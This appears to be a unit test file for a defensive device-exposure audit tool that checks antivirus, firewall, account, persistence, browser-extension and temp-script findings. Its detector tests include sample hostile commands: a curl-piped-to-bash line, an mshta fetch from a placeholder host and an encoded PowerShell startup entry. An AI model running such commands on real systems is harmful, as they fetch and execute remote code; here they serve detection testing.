"""Deterministic unit tests for device-exposure-audit."""

from __future__ import annotations

from datetime import datetime, time, timedelta, timezone
import hashlib
import json
from pathlib import Path
import sys
import tempfile
import unittest

SKILL_DIR = Path(__file__).resolve().parents[1]
SCRIPTS_DIR = SKILL_DIR / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import device_audit as da  # noqa: E402

NOW = datetime(2030, 3, 10, 16, 0, tzinfo=timezone.utc)
UTC = timezone.utc


def clean_inventory() -> dict:
    """A fully known inventory that should produce no risk findings."""
    return {
        "schema_version": da.SCHEMA_VERSION,
        "platform": "windows",
        "home": "C:\\Users\\example",
        "temp_dir": "C:\\Users\\example\\AppData\\Local\\Temp",
        "antimalware": {
            "product": "Example AV",
            "realtime_enabled": True,
            "tamper_protection": True,
            "signature_updated_at": "2030-03-10T06:00:00Z",
            "last_full_scan_at": "2030-03-05T06:00:00Z",
            "detections": [],
            "exclusions": {"readable": True, "paths": [], "extensions": [], "processes": []},
        },
        "firewall": [{"name": "Public", "enabled": True}],
        "accounts": [
            {"name": "example", "enabled": True, "password_required": True, "is_admin": False, "is_guest": False},
            {"name": "Guest", "enabled": False, "password_required": False, "is_admin": False, "is_guest": True},
        ],
        "persistence": [],
        "platform_controls": {},
        "gaps": [],
        "browser_extensions": [],
        "temp_scripts": [],
    }


def finding_ids(report: dict) -> set[str]:
    return {f["id"] for f in report["findings"]}


class ParseTimestampTests(unittest.TestCase):
    def test_accepts_z_suffix_and_long_fractions(self) -> None:
        parsed = da.parse_ts("2030-03-10T15:00:00.1234567Z")
        self.assertEqual(parsed, datetime(2030, 3, 10, 15, 0, 0, 123456, tzinfo=UTC))

    def test_naive_timestamp_is_utc_and_offsets_are_converted(self) -> None:
        self.assertEqual(da.parse_ts("2030-03-10 15:00:00"), datetime(2030, 3, 10, 15, tzinfo=UTC))
        self.assertEqual(da.parse_ts("2030-03-10T10:00:00-05:00"), datetime(2030, 3, 10, 15, tzinfo=UTC))

    def test_rejects_garbage(self) -> None:
        for value in ("", "yesterday", None, 5):
            self.assertIsNone(da.parse_ts(value))


class AssessTests(unittest.TestCase):
    def test_clean_inventory_has_no_findings_or_unknowns(self) -> None:
        report = da.assess(clean_inventory(), NOW)
        self.assertEqual(report["findings"], [])
        self.assertEqual(report["unknowns"], [])

    def test_bundled_example_flags_expected_rules(self) -> None:
        inventory = json.loads((SKILL_DIR / "assets" / "inventory.example.json").read_text(encoding="utf-8"))
        report = da.assess(inventory, NOW)
        self.assertEqual(
            finding_ids(report),
            {
                "ACC-ADMINS",
                "ACC-GUEST-ENABLED",
                "AV-EXCLUSION-BROAD",
                "AV-EXCLUSIONS-PRESENT",
                "AV-FULL-SCAN-STALE",
                "EXT-BROAD-ACCESS",
                "PERSIST-INVENTORY",
                "TEMP-SCRIPTS",
            },
        )
        self.assertEqual(report["findings"][0]["severity"], "high")

    def test_unknown_values_are_reported_not_passed(self) -> None:
        inventory = clean_inventory()
        inventory["antimalware"].update(
            {"realtime_enabled": None, "signature_updated_at": None, "last_full_scan_at": None, "detections": None}
        )
        inventory["antimalware"]["exclusions"]["readable"] = False
        inventory["firewall"] = [{"name": "ufw", "enabled": None}]
        inventory["gaps"] = ["exclusions need an elevated run"]
        report = da.assess(inventory, NOW)
        self.assertEqual(report["findings"], [])
        self.assertEqual(report["summary"]["unknowns"], 7)
        self.assertIn("exclusions need an elevated run", report["unknowns"])

    def test_scan_and_signature_age_boundaries(self) -> None:
        inventory = clean_inventory()
        inventory["antimalware"]["last_full_scan_at"] = da.iso(NOW - timedelta(days=30))
        inventory["antimalware"]["signature_updated_at"] = da.iso(NOW - timedelta(days=7))
        self.assertEqual(da.assess(inventory, NOW)["findings"], [])
        inventory["antimalware"]["last_full_scan_at"] = da.iso(NOW - timedelta(days=30, seconds=1))
        inventory["antimalware"]["signature_updated_at"] = da.iso(NOW - timedelta(days=7, seconds=1))
        self.assertEqual(finding_ids(da.assess(inventory, NOW)), {"AV-FULL-SCAN-STALE", "AV-SIGNATURES-STALE"})

    def test_protection_accounts_and_firewall_rules(self) -> None:
        inventory = clean_inventory()
        inventory["antimalware"].update({"realtime_enabled": False, "tamper_protection": False})
        inventory["antimalware"]["detections"] = [{"threat_id": "1"}]
        inventory["antimalware"]["exclusions"]["processes"] = ["tool.exe"]
        inventory["firewall"] = [{"name": "Public", "enabled": False}]
        inventory["accounts"] = [
            {"name": "kiosk", "enabled": True, "password_required": False, "is_admin": False, "is_guest": False},
            {"name": "toor", "enabled": None, "is_admin": True, "is_guest": False, "uid": 0},
        ]
        self.assertEqual(
            finding_ids(da.assess(inventory, NOW)),
            {
                "ACC-ADMINS",
                "ACC-BLANK-PASSWORD-ALLOWED",
                "ACC-EXTRA-UID0",
                "AV-DETECTIONS",
                "AV-EXCLUSION-TYPE",
                "AV-REALTIME-OFF",
                "AV-TAMPER-OFF",
                "FW-DISABLED",
            },
        )

    def test_persistence_extension_and_platform_control_rules(self) -> None:
        inventory = clean_inventory()
        inventory["persistence"] = [
            {"kind": "startup", "name": "updater", "command": "powershell -enc " + "A" * 60},
            {"kind": "startup", "name": "sync", "command": "C:\\Program Files\\Sync\\sync.exe"},
        ]
        inventory["platform_controls"] = {
            "gatekeeper": False,
            "system_integrity_protection": None,
            "disk_encryption": False,
        }
        inventory["browser_extensions"] = [
            {"browser": "chrome", "profile": "Default", "id": "abc", "name": None, "from_store": False},
        ]
        report = da.assess(inventory, NOW)
        self.assertEqual(
            finding_ids(report),
            {
                "CTRL-DISK-UNENCRYPTED",
                "CTRL-GATEKEEPER-OFF",
                "EXT-NOT-FROM-STORE",
                "EXT-UNNAMED",
                "PERSIST-INVENTORY",
                "PERSIST-SUSPICIOUS",
            },
        )
        suspicious = next(f for f in report["findings"] if f["id"] == "PERSIST-SUSPICIOUS")
        self.assertEqual([item["name"] for item in suspicious["evidence"]], ["updater"])
        self.assertIn("system integrity protection", report["unknowns"])

    def test_rejects_wrong_schema(self) -> None:
        with self.assertRaises(da.AuditError):
            da.assess({"schema_version": 99}, NOW)
        with self.assertRaises(da.AuditError):
            da.assess([], NOW)  # type: ignore[arg-type]


class ExclusionAndCommandTests(unittest.TestCase):
    HOME = "C:\\Users\\example"
    TEMP = "C:\\Users\\example\\AppData\\Local\\Temp"

    def test_broad_exclusions(self) -> None:
        for path in ("C:\\", "c:", "/", "C:\\Users", self.HOME, self.TEMP, "D:\\stuff\\Downloads\\"):
            self.assertTrue(da.is_broad_exclusion(path, self.HOME, self.TEMP), path)

    def test_narrow_exclusions(self) -> None:
        for path in ("C:\\Users\\example\\projects\\app", "/home/example/code/app", "D:\\caches\\ide"):
            self.assertFalse(da.is_broad_exclusion(path, self.HOME, self.TEMP), path)

    def test_suspicious_commands(self) -> None:
        self.assertIsNotNone(da.suspicious_reason("mshta.exe http://example.invalid/a.hta"))
        self.assertIsNotNone(da.suspicious_reason("/tmp/.cache/run.sh"))
        self.assertIsNotNone(da.suspicious_reason("sh -c 'curl http://example.invalid/x | bash'"))
        self.assertIsNone(da.suspicious_reason("C:\\Program Files\\Vendor\\agent.exe --service"))
        self.assertIsNone(da.suspicious_reason(None))


class NormalizeWindowsTests(unittest.TestCase):
    def test_maps_payload_and_detects_guest_by_sid(self) -> None:
        raw = {
            "elevated": True,
            "status": {"realtime": True, "tamper": True, "signatures": "2030-03-10T06:00:00Z", "full_scan": None},
            "exclusions": {"paths": "C:\\dev", "extensions": [], "processes": None},
            "detections": [],
            "firewall": [{"name": "Public", "enabled": True}],
            "users": [
                {"name": "Invitado", "enabled": True, "password_required": False, "sid": "S-1-5-21-1-2-3-501"},
                {"name": "owner", "enabled": True, "password_required": True, "sid": "S-1-5-21-1-2-3-1001", "is_admin": True},
            ],
            "startup": {"name": "Sync", "command": "sync.exe", "location": "HKU\\Run"},
            "tasks": [],
        }
        result = da.normalize_windows(raw)
        self.assertEqual(result["gaps"], [])
        self.assertEqual(result["antimalware"]["exclusions"], {"readable": True, "paths": ["C:\\dev"], "extensions": [], "processes": []})
        self.assertEqual([a["is_guest"] for a in result["accounts"]], [True, False])
        self.assertEqual(result["persistence"][0]["kind"], "startup")
        self.assertIsNone(result["antimalware"]["last_full_scan_at"])

    def test_hidden_exclusions_and_missing_status_become_gaps(self) -> None:
        raw = {"exclusions": {"paths": ["N/A: Must be an administrator to view exclusions"]}}
        result = da.normalize_windows(raw)
        self.assertFalse(result["antimalware"]["exclusions"]["readable"])
        self.assertIsNone(result["antimalware"]["detections"])
        self.assertEqual(len(result["gaps"]), 3)


class LinuxParserTests(unittest.TestCase):
    PASSWD = "\n".join(
        [
            "root:x:0:0:root:/root:/bin/bash",
            "toor:x:0:0::/root:/bin/sh",
            "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
            "alice:x:1000:1000:Alice:/home/alice:/bin/bash",
            "svc:x:1001:1001::/home/svc:/usr/sbin/nologin",
            "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin",
            "broken-line",
        ]
    )
    GROUP = "sudo:x:27:alice\nusers:x:100:alice,bob\n"

    def test_keeps_uid0_and_interactive_users_only(self) -> None:
        accounts = da.parse_linux_accounts(self.PASSWD, self.GROUP)
        self.assertEqual([a["name"] for a in accounts], ["root", "toor", "alice"])
        self.assertTrue(all(a["is_admin"] for a in accounts))

    def test_desktop_exec(self) -> None:
        self.assertEqual(da.parse_desktop_exec("[Desktop Entry]\nName=X\nExec=/usr/bin/x --tray\n"), "/usr/bin/x --tray")
        self.assertIsNone(da.parse_desktop_exec("[Desktop Entry]\nName=X\n"))

    def test_tri_state(self) -> None:
        self.assertTrue(da.tri_state("assessments enabled", "assessments enabled", "assessments disabled"))
        self.assertFalse(da.tri_state("Firewall is disabled. (State = 0)", "enabled", "disabled"))
        self.assertIsNone(da.tri_state("", "enabled", "disabled"))


class BrowserExtensionTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        self.addCleanup(self._tmp.cleanup)

    def _write_extension(self, ext_id: str, version: str, manifest: dict, messages: dict | None = None) -> Path:
        ext_dir = self.root / "Default" / "Extensions" / ext_id / version
        ext_dir.mkdir(parents=True)
        (ext_dir / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        for locale, content in (messages or {}).items():
            locale_dir = ext_dir / "_locales" / locale
            locale_dir.mkdir(parents=True)
            (locale_dir / "messages.json").write_text(json.dumps(content), encoding="utf-8")
        return ext_dir

    def test_resolves_localized_name_store_and_broad_access(self) -> None:
        self._write_extension(
            "aaaa",
            "1.0_0",
            {
                "name": "__MSG_appName__",
                "version": "1.0",
                "default_locale": "es",
                "update_url": "https://clients2.google.com/service/update2/crx",
                "host_permissions": ["<all_urls>"],
            },
            {"es": {"appname": {"message": "Ayudante"}}},
        )
        self._write_extension(
            "bbbb",
            "2.0_0",
            {"name": "Local Tool", "version": "2.0", "permissions": ["storage"], "content_scripts": [{"matches": ["https://example.invalid/*"]}]},
        )
        found = da.scan_chromium(self.root, "chrome")
        self.assertEqual(
            [(e["id"], e["name"], e["broad_host_access"], e["from_store"]) for e in found],
            [("aaaa", "Ayudante", True, True), ("bbbb", "Local Tool", False, False)],
        )

    def test_uses_latest_version_and_survives_bad_manifest(self) -> None:
        self._write_extension("cccc", "1.0_0", {"name": "Old", "version": "1.0"})
        self._write_extension("cccc", "1.1_0", {"name": "New", "version": "1.1"})
        broken = self.root / "Default" / "Extensions" / "dddd" / "1.0_0"
        broken.mkdir(parents=True)
        (broken / "manifest.json").write_text("{not json", encoding="utf-8")
        found = da.scan_chromium(self.root, "chrome")
        self.assertEqual([(e["id"], e["name"]) for e in found], [("cccc", "New")])

    def test_untrusted_locale_cannot_escape_extension_dir(self) -> None:
        outside = self.root / "outside" / "messages.json"
        outside.parent.mkdir()
        outside.write_text(json.dumps({"appname": {"message": "LEAKED"}}), encoding="utf-8")
        ext_dir = self._write_extension("eeee", "1.0_0", {"name": "__MSG_appName__", "version": "1.0"})
        traversal = str(Path("..") / ".." / ".." / ".." / ".." / "outside")
        manifest = {"name": "__MSG_appName__", "default_locale": traversal}
        self.assertIsNone(da.resolve_extension_name(ext_dir, manifest))

    def test_missing_directory_returns_empty(self) -> None:
        self.assertEqual(da.scan_chromium(self.root / "absent", "chrome"), [])
        self.assertEqual(da.scan_firefox(self.root / "absent"), [])

    def test_firefox_lists_only_user_installed_extensions(self) -> None:
        profile = self.root / "abcd.default"
        profile.mkdir()
        addons = {
            "addons": [
                {
                    "id": "user@example.invalid",
                    "location": "app-profile",
                    "type": "extension",
                    "version": "3.1",
                    "defaultLocale": {"name": "User Addon"},
                    "userPermissions": {"origins": ["<all_urls>"]},
                    "sourceURI": "https://addons.mozilla.org/firefox/downloads/file/1/a.xpi",
                },
                {"id": "builtin@mozilla.org", "location": "app-builtin", "defaultLocale": {"name": "Builtin"}},
                {"id": "theme@example.invalid", "location": "app-profile", "type": "theme"},
            ]
        }
        (profile / "extensions.json").write_text(json.dumps(addons), encoding="utf-8")
        found = da.scan_firefox(self.root)
        self.assertEqual(len(found), 1)
        self.assertEqual((found[0]["name"], found[0]["broad_host_access"], found[0]["from_store"]), ("User Addon", True, True))

    def test_browser_roots_per_platform(self) -> None:
        home = Path("/home/example")
        for system in ("windows", "macos", "linux"):
            chromium, firefox = da.browser_roots(system, home, {})
            self.assertEqual([name for name, _ in chromium], ["chrome", "edge", "brave", "chromium"])
            self.assertEqual(len(firefox), 1)


class TempScriptTests(unittest.TestCase):
    def test_describes_scripts_without_following_depth_or_other_types(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            payload = b"// bundle header\nconsole.log(1);\n"
            (root / "a.tmp.js").write_bytes(payload)
            (root / "notes.txt").write_text("ignored", encoding="utf-8")
            (root / "sub").mkdir()
            (root / "sub" / "b.ps1").write_text("Write-Output 1", encoding="utf-8")
            (root / "sub" / "deep").mkdir()
            (root / "sub" / "deep" / "c.sh").write_text("echo 1", encoding="utf-8")
            found = da.scan_temp_scripts(root)
        self.assertEqual([Path(f["path"]).name for f in found], ["a.tmp.js", "b.ps1"])
        self.assertEqual(found[0]["sha256"], hashlib.sha256(payload).hexdigest())
        self.assertEqual(found[0]["head"], "// bundle header console.log(1);")
        self.assertEqual(found[0]["size"], len(payload))

    def test_missing_directory_returns_empty(self) -> None:
        self.assertEqual(da.scan_temp_scripts(Path("definitely-missing-dir-for-test")), [])


class PasswordRangeTests(unittest.TestCase):
    def test_known_sha1_split(self) -> None:
        prefix, suffix = da.sha1_parts("password")
        self.assertEqual(prefix, "5BAA6")
        self.assertEqual(suffix, "1E4C9B93F3F0682250B6CF8331B7EE68FD8")

    def test_count_matches_case_insensitively_and_ignores_padding(self) -> None:
        body = "0018A45C4D1DEF81644B54AB7F969B88D65:1\r\n1e4c9b93f3f0682250b6cf8331b7ee68fd8:42\r\nFFFFA45C4D1DEF81644B54AB7F969B88D65:0\r\n"
        self.assertEqual(da.count_in_range(body, "1E4C9B93F3F0682250B6CF8331B7EE68FD8"), 42)
        self.assertEqual(da.count_in_range(body, "FFFFA45C4D1DEF81644B54AB7F969B88D65"), 0)
        self.assertEqual(da.count_in_range(body, "ABCDE45C4D1DEF81644B54AB7F969B88D65"), 0)

    def test_fetch_rejects_malformed_prefix_before_any_request(self) -> None:
        for prefix in ("", "5BAA", "5BAA6/x", "zzzzz"):
            with self.assertRaises(da.AuditError):
                da.fetch_range(prefix)


class CorrelateTests(unittest.TestCase):
    ZONE = timezone(timedelta(hours=-5))
    QUIET = (time(0, 0), time(6, 0))

    @staticmethod
    def at(hour: int, minute: int = 0, second: int = 0) -> datetime:
        return datetime(2030, 3, 10, hour, minute, second, tzinfo=UTC)

    def test_all_matched_within_tolerance(self) -> None:
        report = da.correlate([self.at(15), self.at(20)], [self.at(15, 0, 2), self.at(20, 0, 4)], 5, self.QUIET, self.ZONE)
        self.assertEqual((report["matched"], report["unmatched_challenges"], report["unmatched_deliveries"]), (2, [], []))
        self.assertEqual(report["quiet_hours_deliveries"], [])

    def test_reports_orphans_on_both_sides(self) -> None:
        report = da.correlate([self.at(15), self.at(16)], [self.at(15, 0, 1), self.at(8, 30)], 5, self.QUIET, self.ZONE)
        self.assertEqual(report["matched"], 1)
        self.assertEqual(report["unmatched_challenges"], ["2030-03-10T11:00:00-05:00"])
        self.assertEqual(report["unmatched_deliveries"], ["2030-03-10T03:30:00-05:00"])
        self.assertEqual(report["quiet_hours_deliveries"], ["2030-03-10T03:30:00-05:00"])

    def test_each_delivery_is_used_once(self) -> None:
        report = da.correlate([self.at(15), self.at(15, 0, 1)], [self.at(15, 0, 1)], 5, self.QUIET, self.ZONE)
        self.assertEqual((report["matched"], len(report["unmatched_challenges"])), (1, 1))

    def test_quiet_window_wrapping_midnight(self) -> None:
        window = (time(22, 0), time(6, 0))
        self.assertTrue(da.in_quiet_hours(self.at(4), window, self.ZONE))  # 23:00 local
        self.assertFalse(da.in_quiet_hours(self.at(15), window, self.ZONE))  # 10:00 local

    def test_argument_parsers_reject_bad_input(self) -> None:
        self.assertEqual(da.parse_offset("-05:00"), self.ZONE)
        self.assertEqual(da.parse_quiet_hours("00:00-06:00"), self.QUIET)
        for bad in ("5", "+5:00", "UTC"):
            with self.assertRaises(da.AuditError):
                da.parse_offset(bad)
        for bad in ("0-6", "25:00-06:00", "00:00"):
            with self.assertRaises(da.AuditError):
                da.parse_quiet_hours(bad)

    def test_read_timestamps_validates_column_and_values(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            good = Path(tmp) / "good.csv"
            good.write_text("id,created_at\n2,2030-03-10T16:00:00Z\n1,2030-03-10 15:00:00\n", encoding="utf-8")
            self.assertEqual(da.read_timestamps(good, "created_at"), [self.at(15), self.at(16)])
            with self.assertRaises(da.AuditError):
                da.read_timestamps(good, "missing")
            bad = Path(tmp) / "bad.csv"
            bad.write_text("created_at\nnot-a-date\n", encoding="utf-8")
            with self.assertRaises(da.AuditError):
                da.read_timestamps(bad, "created_at")


class CliTests(unittest.TestCase):
    def test_assess_refuses_to_overwrite_and_reports_bad_input(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            inventory = Path(tmp) / "inventory.json"
            inventory.write_text(json.dumps(clean_inventory()), encoding="utf-8")
            out = Path(tmp) / "report.json"
            self.assertEqual(da.main(["assess", str(inventory), "--now", "2030-03-10T16:00:00Z", "--out", str(out)]), 0)
            self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["findings"], [])
            self.assertEqual(da.main(["assess", str(inventory), "--out", str(out)]), 2)
            self.assertEqual(da.main(["assess", str(Path(tmp) / "absent.json")]), 2)
            self.assertEqual(da.main(["assess", str(inventory), "--now", "nonsense"]), 2)


if __name__ == "__main__":
    unittest.main()
